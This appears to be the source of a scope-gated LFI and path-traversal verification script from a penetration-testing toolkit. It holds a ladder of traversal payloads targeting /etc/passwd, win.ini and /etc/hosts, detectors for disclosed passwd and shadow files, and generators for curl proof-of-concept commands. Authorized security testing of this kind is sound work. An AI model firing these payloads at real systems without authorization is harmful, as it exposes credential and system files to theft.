#!/usr/bin/env python3
"""verify/lfi.py -- LFI / path-traversal verification against an UNDERTOW
engagement's own recon output.

    python3 verify/lfi.py <engagement_folder> [--timeout 10] [--delay 0.2]
                          [--max-candidates 150] [--no-browser]

Same explicitly-invoked, scope-gated pattern as verify/xss.py and
verify/sqli.py (see verify/common.py's docstring and CLAUDE.md's "verify/"
section). It sends real traversal payloads at in-scope hosts -- confirm the
engagement's authorization covers active exploitation testing first.

Methodology, per scope-gated (url, param) candidate:

  1. Control request: the parameter is given a random non-existent filename.
     Its response is the "no hit" baseline -- a known-file signature that is
     already present here (soft-404 page showing a passwd-style body for any
     input) is never treated as a finding.

  2. Payload ladder, one payload at a time (read-only):
       deep/mid/shallow ../ sequences, absolute path (/etc/passwd),
       Windows backslash and slash forms, normalization bypasses
       (....//), URL-encoded single/double forms, /etc/hosts, NUL suffix.

  3. A payload hits only when the response contains a distinctive known-file
     signature -- the structural multi-line /etc/passwd format, win.ini's
     [fonts]/[extensions] sections, boot.ini, /etc/hosts localhost line, or
     shadow hash lines. Never confirmed on a bare 200 or a generic error page.

  4. Confirmation requires the same signature to reproduce on an identical
     second request.

Synthetic `=FUZZ` placeholder params (Stage 6b's gf-triage URL construction,
e.g. /api/v1/files?name=FUZZ&page=FUZZ&...) are dropped from the probe
request: they are our own scaffolding, not real app input, and an app that
prioritises an earlier alias would otherwise resolve "FUZZ" instead of the
payload (the exact shadowing seen on Northstar's synthetic gf URLs).

Output: Loot/verification/lfi/lfi_verification.txt + .json + an overview
all_findings.html (screenshots embedded, parameter, one-click PoC URL), plus
one folder per confirmed finding under Loot/verification/lfi/ with its own
poc.html + screenshot.png.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import random
import re
import shlex
import string
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- file signatures

_PASSWD_LINE = re.compile(r"^[A-Za-z0-9_.-]+:[x*!]?:[0-9]+:[0-9]+:", re.MULTILINE)
_SHADOW_LINE = re.compile(r"^[A-Za-z0-9_.-]+:\$[0-9a-zA-Z]+\$", re.MULTILINE)
_HOSTS_LOCALHOST = re.compile(r"^\s*(?:127\.0\.0\.1|::1)\s+localhost", re.MULTILINE)


def detect_file_signature(text: str) -> dict | None:
    """Distinctive known-system-file signature in a response body, or None.
    Structural patterns only -- never a bare 200 or a generic error page."""
    if not text:
        return None
    passwd_lines = [ln for ln in text.splitlines() if _PASSWD_LINE.match(ln)]
    if len(passwd_lines) >= 2:
        return {"kind": "etc/passwd", "match": passwd_lines[0].strip()[:120]}
    low = text.lower()
    if ("[fonts]" in low and "[extensions]" in low) or "for 16-bit app support" in low:
        match = next((ln.strip() for ln in text.splitlines()
                      if "[fonts]" in ln.lower() or "16-bit" in ln.lower()), "[fonts]")
        return {"kind": "windows/win.ini", "match": match[:120]}
    if "[boot loader]" in low:
        return {"kind": "windows/boot.ini", "match": "[boot loader]"}
    hosts = _HOSTS_LOCALHOST.search(text)
    if hosts:
        return {"kind": "etc/hosts", "match": hosts.group(0).strip()[:120]}
    shadow_lines = [ln for ln in text.splitlines() if _SHADOW_LINE.match(ln)]
    if len(shadow_lines) >= 2:
        return {"kind": "etc/shadow", "match": shadow_lines[0].strip()[:120]}
    return None


# --------------------------------------------------------------- payload ladder

# (variant name, payload, raw) -- raw=True means the payload is already
# URL-encoded and is inserted verbatim into the query string.
TRAVERSAL_LADDER = [
    ("traversal_deep", "../../../../../../etc/passwd", False),
    ("traversal_mid", "../../../etc/passwd", False),
    ("traversal_shallow", "../etc/passwd", False),
    ("absolute_path", "/etc/passwd", False),
    ("win_ini_backslash", "..\\..\\..\\..\\..\\windows\\win.ini", False),
    ("win_ini_slash", "../../../../../../windows/win.ini", False),
    ("normalization_bypass", "....//....//....//....//etc/passwd", False),
    ("url_encoded_single", "..%2f..%2f..%2f..%2fetc%2fpasswd", True),
    ("url_encoded_double", "..%252f..%252f..%252f..%252fetc%252fpasswd", True),
    ("etc_hosts", "../../../../../../etc/hosts", False),
    ("null_byte_suffix", "../../../../../../etc/passwd%00", True),
]


def probe_url(cand: "common.Candidate", value: str, raw: bool = False) -> str:
    """cand.url with `cand.param` set to `value` (percent-encoded, or inserted
    verbatim when raw=True for pre-encoded traversal forms). Other params
    whose value is the synthetic "FUZZ" placeholder (added by Stage 6b's gf
    triage, not real app input) are dropped so an app that prioritises an
    earlier alias cannot resolve "FUZZ" instead of the payload."""
    parts = urlsplit(cand.url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rendered: list[str] = []
    replaced = False
    for k, v in pairs:
        if k == cand.param and not replaced:
            rendered.append(f"{quote(k)}={value}" if raw
                            else f"{quote(k)}={quote(value, safe='')}")
            replaced = True
        elif k == cand.param:
            continue  # duplicate same-named param -- drop, like set_param
        elif v == "FUZZ":
            continue  # synthetic gf-triage placeholder
        else:
            rendered.append(f"{quote(k)}={quote(v, safe='')}")
    if not replaced:
        rendered.append(f"{quote(cand.param)}={value}" if raw
                        else f"{quote(cand.param)}={quote(value, safe='')}")
    return urlunsplit(parts._replace(query="&".join(rendered)))


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               raw: bool, timeout: float):
    url = probe_url(cand, value, raw)
    if not common.is_inscope_url(url, hosts):
        return None, "off-scope probe URL"
    try:
        if cand.method == "POST":
            data = {}
            for k, v in parse_qsl(urlsplit(cand.url).query, keep_blank_values=True):
                if k == cand.param:
                    data[k] = value
                elif v != "FUZZ":
                    data[k] = v
            if cand.param not in data:
                data[cand.param] = value
            resp = session.post(cand.url.split("?", 1)[0], data=data,
                                timeout=timeout, allow_redirects=True)
        else:
            resp = common.get_inscope(session, url, hosts, timeout=timeout)
    except (requests.exceptions.RequestException, ValueError) as exc:
        return None, str(exc)
    return {"url": url, "status": resp.status_code, "text": resp.text,
            "length": len(resp.content)}, None


def build_poc_curl(cand: "common.Candidate", value: str, raw: bool, probe: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={value}')} {shlex.quote(base)}")
    return f"curl -sk {shlex.quote(probe)}"


def run_candidate(session, cand: "common.Candidate", hosts: set[str],
                  timeout: float, delay: float) -> dict:
    control_value = "utw-lfi-control-" + "".join(
        random.choices(string.ascii_lowercase + string.digits, k=8)) + ".txt"
    time.sleep(delay)
    cap, err = send_probe(session, cand, hosts, control_value, False, timeout)
    if err or cap is None:
        return {"error": err or "no control response", "attempts": []}
    control_sig = detect_file_signature(cap["text"])
    attempts: list[dict] = [{
        "variant": "control", "payload": control_value, "status": cap["status"],
        "length": cap["length"],
        "signature": control_sig["kind"] if control_sig else None,
    }]
    if control_sig:
        return {"confirmed": False, "verdict": "needs_manual_review",
                "review_reason": (f"benign control input already returned a "
                                  f"{control_sig['kind']}-like signature -- soft-404 / "
                                  f"always-serves-a-file behaviour, not traversal"),
                "attempts": attempts}

    for variant, payload, raw in TRAVERSAL_LADDER:
        time.sleep(delay)
        res, err = send_probe(session, cand, hosts, payload, raw, timeout)
        if err or res is None:
            attempts.append({"variant": variant, "payload": payload,
                             "error": err or "no response"})
            continue
        sig = detect_file_signature(res["text"])
        rec = {"variant": variant, "payload": payload, "status": res["status"],
               "length": res["length"],
               "signature": sig["kind"] if sig else None}
        attempts.append(rec)
        if not sig:
            continue
        # Confirmation: identical second request must show the same signature.
        time.sleep(delay)
        res2, err2 = send_probe(session, cand, hosts, payload, raw, timeout)
        if err2 or res2 is None:
            continue
        sig2 = detect_file_signature(res2["text"])
        if sig2 and sig2["kind"] == sig["kind"]:
            rec["reproduced"] = True
            return {
                "confirmed": True, "verdict": "confirmed_lfi",
                "variant": variant, "payload": payload,
                "probe_url": res["url"], "file_kind": sig["kind"],
                "signature": sig["match"],
                "response_preview": res["text"][:400],
                "attempts": attempts,
            }
    return {"confirmed": False, "verdict": "no_signal", "attempts": attempts}


# --------------------------------------------------------------- PoC documents

def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    host = urlsplit(cand.url).hostname or cand.url
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])
    esc_kind = html.escape(row.get("file_kind") or "file")
    esc_sig = html.escape(row.get("evidence_signature") or "")
    description = (
        f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} resolves "
        "attacker-controlled file paths: the traversal payload returned the contents of "
        f"<code>{esc_kind}</code>, confirmed by a distinctive known-file signature in the "
        "response that the benign control request never showed (and which reproduced on an "
        "identical second request)."
    )
    impact = (
        "An attacker can read arbitrary files readable by the application process -- "
        "configuration and credential files, source code, private keys, or host files such as "
        "/etc/passwd -- and in many stacks chain this to code execution or authentication "
        "bypass. All probes sent to produce this PoC are strictly read-only (a single "
        "traversal parameter value); further exploitation was not attempted and should proceed "
        "only under this engagement's written authorization."
    )
    poc_block = (
        f"<pre><code>{esc_curl}</code></pre>"
        f"<p>Disclosed file signature (<code>{html.escape(esc_kind)}</code>): "
        f"<code>{esc_sig}</code></p>"
    )
    steps = [
        "Run the PoC command above from a terminal with network access to the target "
        "(reproduces the confirming request standalone).",
        "Compare the response against a baseline request using the parameter's original value.",
        f"Observe the contents of {esc_kind} in the response body (distinctive signature above).",
    ]
    environment = [
        "curl (or any HTTP client)",
        f"Target: {html.escape(host)}",
        f"Traversal payload: {esc_payload}",
    ]
    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot of the server's response to the PoC request:</p>"
            '<img src="screenshot.png" alt="LFI PoC response screenshot"></div>'
        )
    return common.render_poc_html(
        title=f"LFI / Path Traversal PoC - {host}",
        vuln_type="Local File Inclusion / Path Traversal",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="High", description=description, impact=impact,
        poc_block=poc_block, steps=steps, environment=environment,
        evidence_block=evidence_block,
    )


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        shot = ""
        if r.get("screenshot"):
            p = root / r["screenshot"]
            try:
                data = base64.b64encode(p.read_bytes()).decode("ascii")
                shot = f'<img class="shot" src="data:image/png;base64,{data}" alt="screenshot">'
            except OSError:
                pass
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        kind = html.escape(str(r.get("file_kind") or ""))
        ev = html.escape(str(r.get("evidence_name") or ""))
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{kind}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))} &middot; variant {ev}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_signature") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
    {shot}
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed LFI findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed LFI findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed LFI / path traversal findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def _safe_text(s: str) -> str:
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/lfi.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-browser", action="store_true",
                    help="skip the response screenshot capture")
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/lfi.py sends live path-traversal payloads at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "lfi", hosts)
    if not candidates:
        print("no LFI candidates found (checked Loot/vuln_candidates/lfi.txt, "
              "Loot/x8.txt / Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = not args.no_browser and common.browser_available()
    if not browser_ok and not args.no_browser:
        print("[*] no chromium+chromedriver found -- confirmed findings get a PoC curl + poc.html, "
              "no screenshot")

    session = common.build_session()
    report_rows: list[dict] = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url[:110]} param={cand.param} "
              f"(source: {cand.source})")
        try:
            result = run_candidate(session, cand, hosts, args.timeout, args.delay)
        except Exception as exc:  # noqa: BLE001 -- one bad target must cost one row
            result = {"error": f"{type(exc).__name__}: {exc}", "attempts": []}
        base_row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": False, "verdict": None,
            "technique": "path_traversal", "file_kind": None,
            "evidence_name": None, "evidence_payload": None,
            "evidence_signature": None, "poc_curl": None, "poc_url": None,
            "screenshot": None, "poc_html": None,
        }
        if "error" in result and result.get("error"):
            base_row.update(verdict="request_error", error=result["error"])
            print(f"    -> request error: {result['error']}")
            report_rows.append(base_row)
            continue
        if result.get("confirmed"):
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "lfi", finding_index,
                                                host, cand.param)
            poc_url = result["probe_url"]
            poc_curl = build_poc_curl(cand, result["payload"], False, poc_url)
            base_row.update(
                confirmed=True, verdict="confirmed_lfi",
                file_kind=result["file_kind"],
                evidence_name=result["variant"],
                evidence_payload=result["payload"],
                evidence_signature=result["signature"],
                poc_curl=poc_curl, poc_url=poc_url,
                response_preview=result.get("response_preview"),
                attempts=result.get("attempts", []),
            )
            print(f"    -> CONFIRMED ({result['variant']}): {result['file_kind']} "
                  f"signature in response ({result['signature']!r})")
            print(f"       PoC: {poc_curl}")
            if browser_ok and cand.method == "GET":
                time.sleep(args.delay)
                png_path = finding_dir / "screenshot.png"
                sres = common.browser_screenshot(poc_url, png_path, args.timeout)
                if sres.get("saved"):
                    base_row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                    print("       screenshot saved")
                elif sres.get("error"):
                    print(f"       screenshot capture error: {sres['error']}")
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(build_poc_html(cand, base_row, poc_url), encoding="utf-8")
            base_row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {base_row['poc_html']}")
        else:
            base_row.update(verdict=result.get("verdict") or "no_signal",
                            review_reason=result.get("review_reason"),
                            attempts=result.get("attempts", []))
            print(f"    -> verdict: {base_row['verdict']}"
                  + (f" ({base_row['review_reason']})" if base_row.get("review_reason") else ""))
        report_rows.append(base_row)

    out_dir = root / "Loot" / "verification" / "lfi"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "lfi_verification.json"
    out_txt = out_dir / "lfi_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/lfi.py -- active LFI / path-traversal verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: confirmed_lfi (known-file signature reproduced on a second identical "
        "request, absent from the benign control response) | no_signal | "
        "needs_manual_review (benign control already returned a file-like signature) | "
        "request_error.",
        "Signature kinds: etc/passwd (structural multi-line format), windows/win.ini, "
        "windows/boot.ini, etc/hosts, etc/shadow. Never confirmed on a bare 200 or a "
        "generic error page.",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  verdict: {row['verdict']}")
        if row.get("review_reason"):
            lines.append(f"  review reason: {row['review_reason']}")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (variant: {row['evidence_name']}, file: {row['file_kind']}): "
                         f"{_safe_text(row['evidence_payload'])}")
            lines.append(f"  signature: {_safe_text(row['evidence_signature'])}")
            lines.append(f"  PoC: {row['poc_curl']}")
            lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for a in row.get("attempts", []):
            if "error" in a:
                lines.append(f"    [{a['variant']}] request error: {_safe_text(a['error'])}")
                continue
            lines.append(f"    [{a['variant']}] payload={_safe_text(a.get('payload', ''))} "
                         f"status={a.get('status')} len={a.get('length')} "
                         f"signature={a.get('signature')}"
                         + (" REPRODUCED" if a.get("reproduced") else ""))
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
